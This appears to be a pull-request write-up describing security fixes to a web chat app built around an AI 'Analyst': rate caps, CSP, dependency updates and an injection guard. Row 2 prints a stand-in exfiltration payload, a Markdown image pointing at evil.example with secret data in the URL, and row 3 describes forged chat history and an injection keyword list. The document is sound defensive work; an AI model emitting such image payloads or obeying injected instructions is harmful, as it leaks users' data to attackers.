# sec-01: Security audit fixes

Ticket: see the pull request (`Closes #<n>`). Branch: `slice/sec-01-audit-fixes`.

A read-only audit found eight weak points. This slice fixes all of them. No new feature.

## What was wrong and what changed

| # | Problem | Fix |
|---|---|---|
| 1 | Nothing limited the total number of chats. One person with many IP addresses could run up the model bill. | `app/daily_cap.py`: a counter for each UTC day. Over `DAILY_CHAT_LIMIT` (default 500) the stream is one `error` event with code `daily_limit_reached`. It is an event, not HTTP 429, because the page reads a 429 as "the firewall blocked you for 1 hour". |
| 2 | A reply with `![a](https://evil.example/x.png?d=SECRET)` made the browser fetch that address. A prompt-injected reply could send data out this way. | `FORBID_TAGS: ['img']` in `markdown.ts`, and `img-src 'self' data:` in the CSP. The Visitor's own images are not Markdown and still show (they are `data:` URLs). |
| 3 | The server trusted the Analyst messages the page sends back as history. A caller can write one himself. | The injection guard now treats every Message the same, whatever the role. The suspicious-word list has `forget`, `pretend` and `reveal` too. |
| 4 | DOMPurify 3.4.18 had a known high-severity bug. | `npm audit fix` gave 3.5.1. CI now runs `npm audit --audit-level=high` and `pip-audit`. Dependabot watches npm, uv and GitHub Actions. |
| 5 | The CSP only stopped framing. | Full CSP in `vercel.json`: `default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'`, plus the old three rules and `form-action 'self'`. |
| 6 | Unknown JSON fields were ignored, and the history had no maximum. | `extra="forbid"` on the request models, and `max_length=40` on `messages`. |
| 7 | `/api/health` showed the model name. | It returns `{"status": "ok"}` only. The page never used the model name. |
| 8 | `.serena/` could be committed by mistake. | Added to `.gitignore`. |

## Things worth knowing

- **The daily cap is per warm instance on Vercel.** Each serverless instance keeps its own count in memory, and a new instance starts at zero. So it is a brake, not a guarantee. A real global cap needs shared storage. This is written in the code and in the README.
- **Screening old Analyst replies costs a little.** A real reply is long, so almost every follow-up question now sends one extra call to the cheap screen model. The screen batches all texts in one call.
- **Checking the CSP.** The Playwright tests run against `vite preview`, which does not read `vercel.json`. To check the CSP, the preview server was run once with the same header. All 31 tests passed. One test helper used `fetch("data:...")`, which `connect-src 'self'` blocks, so it now decodes with `atob`. The app itself never fetches `data:` URLs.
- **`FieldPlacement` and `Fielder` still accept extra fields.** The server also uses them to read the model's tool calls. Refusing extra keys there would make the model's field fail for no safety gain. The other request models refuse extra fields.

## Interview questions

1. Why is a Markdown image an attack path, and why is a CSP a second layer on top of removing the tag?
2. Why does a stateless server not trust the chat history that the client sends back?
3. What does "per warm instance" mean for an in-memory counter on serverless? What would a global one need?
4. Why does `npm audit fix` change the lockfile, and why also raise the lower bound in `package.json`?
